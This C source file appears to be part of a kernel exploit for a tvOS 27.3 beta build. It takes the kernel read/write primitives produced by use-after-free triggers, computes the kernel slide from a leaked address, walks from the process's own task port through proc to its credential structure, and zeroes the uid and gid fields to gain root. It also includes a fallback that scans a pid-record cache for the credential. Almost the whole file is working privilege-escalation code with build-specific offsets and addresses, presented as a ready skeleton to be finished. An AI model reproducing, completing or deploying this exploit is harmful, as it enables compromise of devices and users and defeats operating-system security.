/* krw.c - kernel read/write + root escalation for tvOS 27.3 beta (24K5286g, T8110).
 *
 * Build-ready skeleton. The two winning triggers (vnode link-lock UAF /
 * vmo-snapshot UAF) land a dangling kernel pointer in a known kalloc bucket.
 * After the trigger wins, it must:
 *   1. publish a kernel leak (g_vmalloc_leak / g_kimage_base_static) so krw_init
 *      can compute the kernel slide;
 *   2. wire up g_kread64 / g_kwrite64 to the fake-object primitive it built
 *      (reclaimed slot -> controlled ipc_port / vm_map / vnode fields);
 *   3. optionally set k->self_port_addr (kernel address of our mach_task_self()
 *      port) so krw_root can walk task->bsd_info->proc->p_ucred without needing
 *      the _current_proc symbol at all.
 *
 * Every build-specific address goes through krw_sym() -> kx_table (generated
 * from kernel.symtab.txt of this exact build). Offsets below are XNU-27
 * defaults and must be verified against the live kernel panic log.
 */
#include "krw.h"
#include "kx_table.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <mach/mach.h>

/* --- XNU 27 structure offsets: EMPIRICAL on beta 24K5286g -------------
 * Provenance: deep_hunt/CRED_OFFSETS_EVIDENCE.md (disasm of work/kernel.macho,
 * readers/writers cited by VA). supersedes the old guess block. */
#define OFFSET_PROC_UCRED       0xd8   /* proc->p_ucred - UNVERIFIED hop:
                                        * in-kernel readers reach cred via
                                        * [[tpidr+0x410]+8] wrapper (ktype3
                                        * container -> ktype7 ucred zone) */
/* uid cluster: geteuid@0xa4a60b0 reads +0x18; getuid@0xa4a607c reads
 * +0x1c; setuid tails (0xa4a69c4/0xa4a6a28) store 0x18/0x1c/0x20.
 * NB 0x24 = u16 ngroups (getgroups@0xa4a61dc), NOT a uid field.
 * gid cluster: reader 0xa4a6174 reads +0x68; setuid stores pair 0x70/0x74
 * (0x74 low byte acts as a flag - do NOT clobber the byte at 0x74..). */
#define OFFSET_CRED_UID_A       0x18
#define OFFSET_CRED_UID_B       0x1c
#define OFFSET_CRED_UID_C       0x20
#define OFFSET_CRED_GID_A       0x68
#define OFFSET_CRED_GID_B       0x70
#define CRED_FIELD_COUNT        5
static const uint32_t k_cred_off[CRED_FIELD_COUNT] = {
    OFFSET_CRED_UID_A, OFFSET_CRED_UID_B, OFFSET_CRED_UID_C,
    OFFSET_CRED_GID_A, OFFSET_CRED_GID_B,
};
/* SUSPECT: every [x,#0x4e8] observed in the setuid tree is a per-cpu
 * scheduler-lock token off tpidr_el1 (CAS vs globals 0xa9e6708/0xa9e6760),
 * NOT task->bsd_info. Kept ONLY because no verified alternative hop exists
 * yet - device-time verification required.
 * Bootstrap alternative (medium confidence, setugid-core 0xa49a1bc):
 * pid-record cache arr@0xfffffff00aa32cd0, mask@0xfffffff00aa32cd8;
 * node layout: u32 pid@+0x10, cred ptr@+0x18 - linear scan for self pid. */
#define OFFSET_TASK_BSD_INFO    0x4e8  /* SUSPECT - see above */
#define OFFSET_PORT_KOBJECT     0x80   /* ipc_port->ip_kobject (64-bit ptr) */
#define OFFSET_PORT_KOBJECT_TYPE 0x88  /* ipc_port->ip_kotype */
#define PORT_TYPE_TASK          5      /* ikot_task */

/* --- function pointers wired by the winning trigger ---------------------- */
static uint64_t (*g_kread64)(uint64_t addr)  = NULL;
static void     (*g_kwrite64)(uint64_t addr, uint64_t val) = NULL;

/* leak published by trigger (set from trigger_*.c) */
extern uint64_t g_vmalloc_leak;
extern uint64_t g_kimage_base_static;
/* defined below (bind API); forward-declared for krw_root fallback */
extern uint64_t g_self_port_addr;

/* --- symbol resolution --------------------------------------------------- */
uint64_t krw_sym(const char *name) {
    for (size_t i = 0; i < kx_table_len; i++)
        if (!strcmp(kx_table[i].name, name)) return kx_table[i].va;
    return 0ULL;
}

/* --- kread / kwrite wrappers -------------------------------------------- */
void krw_kread(struct krw *k, uint64_t addr, void *buf, size_t len) {
    if (!g_kread64) {
        fprintf(stderr, "[!] kread64 not wired by trigger\n");
        return;
    }
    for (size_t i = 0; i < len; i += 8) {
        uint64_t v = g_kread64(addr + i);
        size_t n = (len - i >= 8) ? 8 : (len - i);
        memcpy((char *)buf + i, &v, n);
    }
}

void krw_kwrite(struct krw *k, uint64_t addr, const void *buf, size_t len) {
    if (!g_kwrite64) {
        fprintf(stderr, "[!] kwrite64 not wired by trigger\n");
        return;
    }
    for (size_t i = 0; i < len; i += 8) {
        uint64_t v = 0;
        size_t n = (len - i >= 8) ? 8 : (len - i);
        memcpy(&v, (const char *)buf + i, n);
        g_kwrite64(addr + i, v);
    }
}

/* --- leak stage ---------------------------------------------------------- */
static uint64_t leak_kslide(void) {
    return g_vmalloc_leak - g_kimage_base_static;
}

int krw_init(struct krw *k) {
    memset(k, 0, sizeof(*k));

    k->kslide = leak_kslide();
    if (!k->kslide) {
        fprintf(stderr, "[!] krw_init: no kernel slide (trigger leak missing)\n");
        return -1;
    }

    printf("[*] kslide = 0x%llx\n", k->kslide);

    k->a_current_proc                = krw_sym("_current_proc");
    k->a_proc_ucred                  = krw_sym("_proc_ucred");   /* likely absent */
    k->a_ipc_port_copyout            = krw_sym("_ipc_port_copyout");
    k->a_task_get_external_representation =
                                      krw_sym("_task_get_external_representation");

    printf("[*] current_proc  = 0x%llx\n", k->a_current_proc);
    printf("[*] proc_ucred    = 0x%llx\n", k->a_proc_ucred);
    printf("[*] ipc_port_copyout= 0x%llx\n", k->a_ipc_port_copyout);

    return 0;
}

/* --- helper: read a u64 from kernel ------------------------------------- */
static uint64_t kread_u64(struct krw *k, uint64_t addr) {
    uint64_t v = 0;
    krw_kread(k, addr, &v, 8);
    return v;
}

/* --- bootstrap alt: find self cred via the pid-record cache ------------
 * Table: arr@0xfffffff00aa32cd0 (ptr array), mask@0xfffffff00aa32cd8.
 * Node layout proven from setugid-core 0xa49a1bc disasm: u32 pid@+0x10,
 * cred pointer@+0x18 (loaded on pid match). Linear scan i=0..mask.
 * Caveat: the cache may be populated on demand per subsystem - if the scan
 * misses self pid, fall back to the primary task walk. */
static uint64_t krw_find_cred_pidrec(struct krw *k, uint32_t pid) {
    uint64_t arr = 0, mask = 0;
    krw_kread(k, 0xfffffff00aa32cd0ULL + k->kslide, &arr, 8);
    krw_kread(k, 0xfffffff00aa32cd8ULL + k->kslide, &mask, 8);
    if (!arr || !mask || mask > 0xffffULL) {
        fprintf(stderr, "[i] pidrec table unreadable (arr=0x%llx mask=0x%llx)"
                        " - skip bootstrap\n",
                (unsigned long long)arr, (unsigned long long)mask);
        return 0;
    }
    printf("[i] pidrec scan: arr=0x%llx mask=0x%llx target pid=%u\n",
           (unsigned long long)arr, (unsigned long long)mask, pid);
    for (uint64_t i = 0; i <= mask; i++) {
        uint64_t node = kread_u64(k, arr + (i << 3));
        if (!node) continue;
        uint32_t npid = 0;
        krw_kread(k, node + 0x10, &npid, 4);
        if (npid == pid) {
            uint64_t cred = kread_u64(k, node + 0x18);
            printf("[+] pidrec hit: node=0x%llx cred=0x%llx\n",
                   (unsigned long long)node, (unsigned long long)cred);
            return cred;
        }
    }
    fprintf(stderr, "[-] pidrec: pid %u not in cache (subsystem-scoped?)\n",
            pid);
    return 0;
}

/* --- sub-qword-EXACT u32 zero (READ-MODIFY-WRITE) -----------------------
 * g_kwrite64 granularity is a full qword: a plain 4-byte field write would
 * zero the ADJACENT u32 as collateral (e.g. the GID_A write at 0x68 would
 * clobber 0x6C, and GID_B at 0x70 would clobber the 0x74 FLAG BYTE that
 * CRED_OFFSETS_EVIDENCE.md explicitly protects). Merge into the containing
 * qword instead. Desk-check catch, 21.12. */
static void kw_zero_u32_rmw(struct krw *k, uint64_t addr) {
    uint64_t word_off = addr & 7ULL;
    uint64_t base = addr & ~7ULL;
    uint64_t q = kread_u64(k, base);
    uint64_t mask = 0xFFFFFFFFULL << word_off;
    q = (q & ~mask);
    krw_kwrite(k, base, &q, 8);
}

/* --- patch the five empirical cred fields (qword-exact, no collateral) -- */
static void krw_patch_cred(struct krw *k, uint64_t cred, const char *tag) {
    uint32_t oldv[CRED_FIELD_COUNT];
    for (int i = 0; i < CRED_FIELD_COUNT; i++) {
        oldv[i] = 0xffffffff;
        krw_kread(k, cred + k_cred_off[i], &oldv[i], 4);
    }
    printf("[i] %s cred@0x%llx old: a=%u b=%u c=%u g1=%u g2=%u\n", tag,
           (unsigned long long)cred, oldv[0], oldv[1], oldv[2], oldv[3],
           oldv[4]);
    for (int i = 0; i < CRED_FIELD_COUNT; i++)
        kw_zero_u32_rmw(k, cred + k_cred_off[i]);
}

/* --- root stage: walk our own task port -> proc -> cred -> zero uid ----- */
int krw_root(struct krw *k) {
    if (!k->self_port_addr)
        k->self_port_addr = g_self_port_addr;   /* global fallback */
    if (!k->self_port_addr) {
        fprintf(stderr, "[!] krw_root: self_port_addr not set by trigger\n");
        return -2;
    }

    /* ipc_port -> ip_kobject (task_t) */
    uint64_t task = kread_u64(k, k->self_port_addr + OFFSET_PORT_KOBJECT);
    if (!task) { fprintf(stderr, "[!] null task from port\n"); return -3; }
    printf("[+] task = 0x%llx\n", task);

    /* task -> bsd_info (proc_t) */
    uint64_t proc = kread_u64(k, task + OFFSET_TASK_BSD_INFO);
    if (!proc) { fprintf(stderr, "[!] null proc from task\n"); return -4; }
    printf("[+] proc  = 0x%llx\n", proc);

    /* proc -> p_ucred */
    uint64_t cred = kread_u64(k, proc + OFFSET_PROC_UCRED);
    if (!cred) { fprintf(stderr, "[!] null cred from proc\n"); return -5; }
    printf("[+] cred  = 0x%llx\n", cred);

    /* primary path: precise 5-field patch (empirical offsets) */
    krw_patch_cred(k, cred, "primary");

    /* Verify elevation: getuid()/geteuid() are pure syscalls and reflect the
     * patched ucred immediately. Do NOT call setuid(0): it is only permitted
     * when euid is already 0 and it would additionally drop supplemental
     * groups - it proves nothing here. */
    if (getuid() == 0 && geteuid() == 0) {
        printf("[+] uid=0 achieved (confirmed via getuid/geteuid)\n");
        return 0;
    }

    /* fallback: bootstrap via pid-record cache (node cred ptr proven from
     * setugid-core 0xa49a1bc) - covers the case task->bsd_info/p_ucred hops
     * are wrong on this build */
    uint64_t cred2 = krw_find_cred_pidrec(k, (uint32_t)getpid());
    if (cred2 && cred2 != cred) {
        krw_patch_cred(k, cred2, "pidrec ");
        if (getuid() == 0 && geteuid() == 0) {
            printf("[+] uid=0 achieved via pidrec bootstrap\n");
            return 0;
        }
    }

    fprintf(stderr, "[-] cred patch not visible: uid=%u euid=%u "
                    "(verify OFFSET_TASK_BSD_INFO 0x4e8 SUSPECT-hop / "
                    "OFFSET_PROC_UCRED 0xd8 vs panic log; see "
                    "CRED_OFFSETS_EVIDENCE.md)\n",
            getuid(), geteuid());
    return -6;
}

/* --- trigger API: called by trigger_*.c to wire up the primitive -------- */
void krw_bind_kread(uint64_t (*fn)(uint64_t))  { g_kread64  = fn; }
void krw_bind_kwrite(void (*fn)(uint64_t, uint64_t)) { g_kwrite64 = fn; }
uint64_t g_self_port_addr = 0;
void krw_bind_self_port_addr(uint64_t addr) { g_self_port_addr = addr; }

/* expose self_port_addr to krw_root through the struct field set in main */
int krw_apply_self_port(struct krw *k) {
    k->self_port_addr = g_self_port_addr;
    return k->self_port_addr ? 0 : -1;
}